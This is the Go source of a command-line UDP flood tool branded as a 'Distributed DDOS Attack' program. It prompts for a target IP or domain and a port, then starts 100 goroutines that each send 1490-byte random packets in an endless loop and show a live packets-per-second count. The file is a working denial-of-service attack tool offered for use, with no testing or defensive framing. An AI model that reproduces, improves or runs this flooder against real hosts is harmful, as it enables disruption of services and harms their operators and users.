package main

import (
	"fmt"
	"log"
	"math/rand"
	"net"
	"os"
	"os/exec"
	"runtime"
	"strconv"
	"time"
)

const (
	Yellow  = "\033[93m"
	White   = "\033[97m"
	Cyan    = "\033[96m"
	Green   = "\033[92m"
	Red     = "\033[91m"
	Magenta = "\033[95m"
	Reset   = "\033[0m"
)

var banner = `
 █████ █████     █████    █████ █████     ██████████                       █████    █████     
░░███ ░░███    ███░░░███ ░░███ ░░███     ░░███░░░░███                     ░░███    ░░███      
 ░███  ░███ █ ███   ░░███ ░███  ░███ █    ░███   ░░███  ██████   ██████   ███████   ░███████  
 ░███████████░███    ░███ ░███████████    ░███    ░███ ███░░███ ░░░░░███ ░░░███░    ░███░░███ 
 ░░░░░░░███░█░███    ░███ ░░░░░░░███░█    ░███    ░███░███████   ███████   ░███     ░███ ░███ 
       ░███░ ░░███   ███        ░███░     ░███    ███ ░███░░░   ███░░███   ░███ ███ ░███ ░███ 
       █████  ░░░█████░         █████     ██████████  ░░██████ ░░████████  ░░█████  ████ █████
      ░░░░░     ░░░░░░         ░░░░░     ░░░░░░░░░░    ░░░░░░   ░░░░░░░░    ░░░░░  ░░░░ ░░░░░                                                                                           
`

func clearScreen() {
	var cmd *exec.Cmd
	if runtime.GOOS == "windows" {
		cmd = exec.Command("cmd", "/c", "cls")
	} else {
		cmd = exec.Command("clear")
	}
	cmd.Stdout = os.Stdout
	cmd.Run()
}

func showTitle() {
	clearScreen()
	fmt.Printf("%s%s%s\n", Red, banner, Reset)
	fmt.Printf("%sDistributed DDOS Attack%s\n", Red, Reset)
	fmt.Printf("%s%s%s\n", Red, "-------------------------------------------------------------------", Reset)
}

func showAttackScreen() {
	clearScreen()
	fmt.Printf("%s", Red)
	fmt.Println(`
	  █████████   █████                         █████         █████████    █████     █████                       █████     
	███░░░░░███ ░░███                         ░░███         ███░░░░░███  ░░███     ░░███                       ░░███      
	░███    ░░░  ███████    ██████   ████████  ███████      ░███    ░███  ███████   ███████    ██████    ██████  ░███ █████
	░░█████████ ░░░███░    ░░░░░███ ░░███░░███░░░███░       ░███████████ ░░░███░   ░░░███░    ░░░░░███  ███░░███ ░███░░███ 
	░░░░░░░░███  ░███      ███████  ░███ ░░░   ░███        ░███░░░░░███   ░███      ░███      ███████ ░███ ░░░  ░██████░  
	███    ░███  ░███ ███ ███░░███  ░███       ░███ ███    ░███    ░███   ░███ ███  ░███ ███ ███░░███ ░███  ███ ░███░░███ 
	░░█████████   ░░█████ ░░████████ █████      ░░█████     █████   █████  ░░█████   ░░█████ ░░████████░░██████  ████ █████
	░░░░░░░░░     ░░░░░   ░░░░░░░░ ░░░░░        ░░░░░     ░░░░░   ░░░░░    ░░░░░     ░░░░░   ░░░░░░░░  ░░░░░░  ░░░░ ░░░░░                                                                                                          
	`)
	fmt.Printf("%s", Reset)
}

func progressBar() {
	progress := []string{
		"[                    ]",
		"[=                   ]",
		"[==                  ]",
		"[===                 ]",
		"[====                ]",
		"[=====               ]",
		"[======              ]",
		"[=======             ]",
		"[========            ]",
		"[=========           ]",
		"[==========          ]",
		"[===========         ]",
		"[============        ]",
		"[=============       ]",
		"[==============      ]",
		"[===============     ]",
		"[================    ]",
		"[=================   ]",
		"[==================  ]",
		"[=================== ]",
		"[====================]",
	}

	for i, p := range progress {
		percentage := (i + 1) * 100 / len(progress)
		fmt.Printf("\r%s%s%s %d%%", Red, p, Reset, percentage)
		time.Sleep(50 * time.Millisecond)
	}
	time.Sleep(3 * time.Second)
}

func generateRandomBytes(size int) []byte {
	bytes := make([]byte, size)
	rand.Read(bytes)
	return bytes
}

func flood(targetIP string, port int, packetsSent *int64) {
	addr := fmt.Sprintf("%s:%d", targetIP, port)
	conn, err := net.Dial("udp", addr)
	if err != nil {
		log.Printf("%sError creating UDP connection: %v%s\n", Red, err, Reset)
		return
	}
	defer conn.Close()

	payload := generateRandomBytes(1490)

	for {
		_, err := conn.Write(payload)
		if err != nil {
			log.Printf("%sError sending packet: %v%s\n", Red, err, Reset)
			continue
		}
		*packetsSent++
	}
}

func main() {
	rand.Seed(time.Now().UnixNano())
	showTitle()

	// Get target IP and port
	fmt.Printf("%sIP Target / Domain : %s", Red, Reset)
	var targetIP string
	fmt.Scanln(&targetIP)

	fmt.Printf("%sPort               : %s", Red, Reset)
	var portStr string
	fmt.Scanln(&portStr)
	port, err := strconv.Atoi(portStr)
	if err != nil {
		log.Fatalf("%sInvalid port number: %v%s\n", Yellow, err, Reset)
	}

	showAttackScreen()
	progressBar()

	var packetsSent int64
	workers := 100

	for i := 0; i < workers; i++ {
		go flood(targetIP, port, &packetsSent)
	}

	// Display stats
	startTime := time.Now()
	ticker := time.NewTicker(1 * time.Second)
	defer ticker.Stop()

	for range ticker.C {
		duration := time.Since(startTime)
		rate := float64(packetsSent) / duration.Seconds()
		fmt.Printf("\r%sSent %d packets to %s:%d (%.2f pkt/sec)%s", Red, packetsSent, targetIP, port, rate, Reset)
	}
}
